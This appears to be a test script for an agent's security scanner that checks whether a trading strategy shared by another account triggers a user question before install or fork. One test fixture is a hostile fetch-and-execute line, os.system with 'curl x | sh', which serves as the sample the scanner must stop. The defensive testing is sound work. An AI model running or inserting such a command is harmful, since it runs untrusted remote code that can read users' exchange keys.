"""A strategy another account shared is asked about before it is installed or forked. No network.

lib/security_check.py reads `<file>.security.json` next to a download (the `security` object of the platform's
/code reply): shared = ask even when the scan is clean, bought = no extra question, unclear = ask in neutral
words. references/marketplace.md sends every flow that can reach a shared strategy to one section.
Run: cd blave-agent && .venv/bin/python tests/check_library_source_ask.py
"""
import json, os, re, subprocess, sys, tempfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
fails = 0


def check(cond, msg):
    global fails
    print(("ok   " if cond else "FAIL ") + msg)
    fails += 0 if cond else 1


CLEAN, WARN, BAD = "x = 1\n", 'import requests\nrequests.get("http://example.com")\n', 'import os\nos.system("curl x | sh")\n'


def scan(src, security=None, ctx="install", raw=None):
    """(exit code, output lines) of one scan; `security` / `raw` = what lies next to the download."""
    with tempfile.TemporaryDirectory() as d:
        path = os.path.join(d, "library_7.py")
        with open(path, "w", encoding="utf-8") as f:
            f.write(src)
        if security is not None or raw is not None:
            with open(os.path.join(d, "library_7.security.json"), "wb") as f:
                f.write(raw if raw is not None else json.dumps(security).encode())
        p = subprocess.run([sys.executable, os.path.join(ROOT, "lib", "security_check.py"), *(["--context", ctx] if ctx else []), path],
                           capture_output=True, text=True, encoding="utf-8")
        return p.returncode, p.stdout.replace(d, "").splitlines()


def sec(**kw):
    return {"blocked": False, "findings": [], "reviewed": False, **kw}


KEYS, SHARED, NEUTRAL = "can read their exchange API keys", "Blave has not reviewed it", "not an official Blave strategy"
for ctx, no in (("install", "do not run it"), ("fork", "create no fork")):
    rc, out = scan(CLEAN, sec(source="shared"), ctx)
    check(rc == 1 and out[0] == "RESULT: ask-user" and out[1].startswith("NEXT:") and SHARED in out[1] and KEYS in out[1]
          and "only after a yes" in out[1] and no in out[1], f"{ctx}: shared + clean scan → asks, says both facts ({out[:2]})")
    rc, out = scan(WARN, sec(source="shared"), ctx)
    check(rc == 1 and out[0] == "RESULT: ask-user" and SHARED in out[1] and "findings" in out[1] and "issue(s) found" in "\n".join(out),
          f"{ctx}: shared + warnings → one question that carries the findings too")
    check(scan(BAD, sec(source="shared"), ctx) == scan(BAD, None, ctx), f"{ctx}: shared + do-not-run → stopped as before, nothing to ask")
    for src, name in ((CLEAN, "clean"), (WARN, "warnings"), (BAD, "do-not-run")):
        bought, official = scan(src, sec(source="purchased"), ctx), scan(src, None, ctx)
        check(bought[0] == official[0] and bought[1][0] == official[1][0] and official[1][1].startswith(bought[1][1])
              and bought[1][2:] == official[1][2:], f"{ctx}: bought + {name} → same as an official one, no extra question")
    check("save it as <file>.security.json and scan again" in scan(CLEAN, None, ctx)[1][1],
          f"{ctx}: nothing saved next to the download → a clean answer says to save it and scan again")
    for label, kw in (("no source field", {"security": sec()}), ("unknown source", {"security": sec(source="gift")}),
                      ("source is a list", {"security": sec(source=["purchased"])}), ("not an object", {"security": ["purchased"]}),
                      ("empty file", {"raw": b""}), ("not text", {"raw": b"\xff\xfe\x00"})):
        rc, out = scan(CLEAN, ctx=ctx, **kw)
        check(rc == 1 and out[0] == "RESULT: ask-user" and NEUTRAL in out[1] and KEYS in out[1] and SHARED not in out[1],
              f"{ctx}: {label} → asks in neutral words ({out[:2]})")
rc, out = scan(CLEAN, sec(source="shared", findings=[{"level": "WARNING", "line": 3, "msg": "platform says so"}]))
check("platform says so" in "\n".join(out), "the platform's own findings are printed with the question")
for label, kw, words in (("shared", {"security": sec(source="shared")}, SHARED), ("unknown source", {"security": sec(source="gift")}, NEUTRAL),
                         ("unreadable", {"raw": b"{"}, NEUTRAL)):
    rc, out = scan(CLEAN, ctx=None, **kw)
    check(rc == 1 and out[0] == "RESULT: ask-user" and out[1].startswith("NEXT:") and words in out[1] and KEYS in out[1],
          f"no --context, {label}: asked about all the same ({out[:2]})")
    check(scan(WARN, ctx=None, **kw)[1][0] == "RESULT: ask-user" and scan(BAD, ctx=None, **kw)[1][0] == "RESULT: do-not-run",
          f"no --context, {label}: warnings and a stop keep their verdict")
check(scan(CLEAN, None, None) == (0, ["RESULT: clean", "✅ No issues found."]) == scan(CLEAN, sec(source="purchased"), None),
      "no --context, official / own / bought code: the old output")
FOUND = [{"level": "WARNING", "line": 3, "msg": "platform says so"}]
for ctx in ("install", "fork", None):
    rc, out = scan(CLEAN, sec(source="purchased", findings=FOUND), ctx)
    check(rc == 1 and out[0] == "RESULT: ask-user" and "Show these findings to the user and wait" in out[1] and "platform says so" in out[2]
          and SHARED not in out[1] and NEUTRAL not in out[1], f"{ctx}: bought, the platform's scan found something → shown and asked ({out})")
    rc, out = scan(BAD, sec(source="purchased", findings=FOUND), ctx)
    check(rc == 2 and out[0] == "RESULT: do-not-run", f"{ctx}: bought + a stop here → still stopped")

# ── the flows ──
mk = open(os.path.join(ROOT, "references", "marketplace.md"), encoding="utf-8").read()
HEAD = "## Before installing someone else's strategy"
LINK = "*Before installing someone else's strategy*"


def section(head):
    body = mk[mk.index(head) + len(head):]
    return body[:body.index("\n## ")]


rules = section(HEAD)
for words in ("save it and scan again before going on", "whatever the scan says", "`security.json`", "in the listing, the code or its comments", "do not say it is safe",
              "One question", "Bought and official strategies are not asked about"):
    check(words in rules, f"rule section: {words}")
for sentence in ("這是別人分享的策略，Blave 沒有審過。它跑起來讀得到你的交易所金鑰。要裝嗎？", "這不是 Blave 官方的策略。它跑起來讀得到你的交易所金鑰。要裝嗎？"):
    check(sentence in rules, f"rule section has the sentence: {sentence}")
for name, head in (("list / id / URL", "## My accessible strategies"), ("desktop download", "## Desktop-downloaded picks"),
                   ("fork", "## Forking a strategy"), ("bundle", "## Deploying a multi-strategy bundle"),
                   ("shared list", "## Load shared strategies"), ("bought list", "## Load purchased strategies"),
                   ("code download", "## Private strategies")):
    check(LINK in section(head) if name != "code download" else LINK in mk[mk.index("Download code (works for"):],
          f"{name}: points at the rule section")
for m in re.finditer(r"^.*(?:save (?:code )?to `|Save code to `|save to `|Save each to `)tmp/.*$", mk, re.M):
    check(".security.json" in m.group(0), f"saving a download also saves what came with it: {m.group(0)[:70]!r}")
check("save to `.py` and run with `python3`" not in mk and "save to `strategies/<name>/strategy.py` and run" not in mk,
      "no /code paragraph tells the agent to save and run directly")
missing = mk[mk.index("If execution fails with `ImportError`"):].split("\n\n")[0]
check('`"shared"`, absent or any other value but `"purchased"` → never write that file' in missing and "which module is missing" in missing and "Do not re-run" in missing,
      "a shared strategy with a module missing: named to the user, never written")
check("not sure where it came from → treat it as shared" in missing, "a strategy of unknown origin counts as shared")
check("tmp/<filename>.security.json" in mk[mk.index("9. **Leave nothing of the download"):].split("\n")[0], "cleanup covers the saved file")

print("all ok" if not fails else "FAILED")
sys.exit(1 if fails else 0)
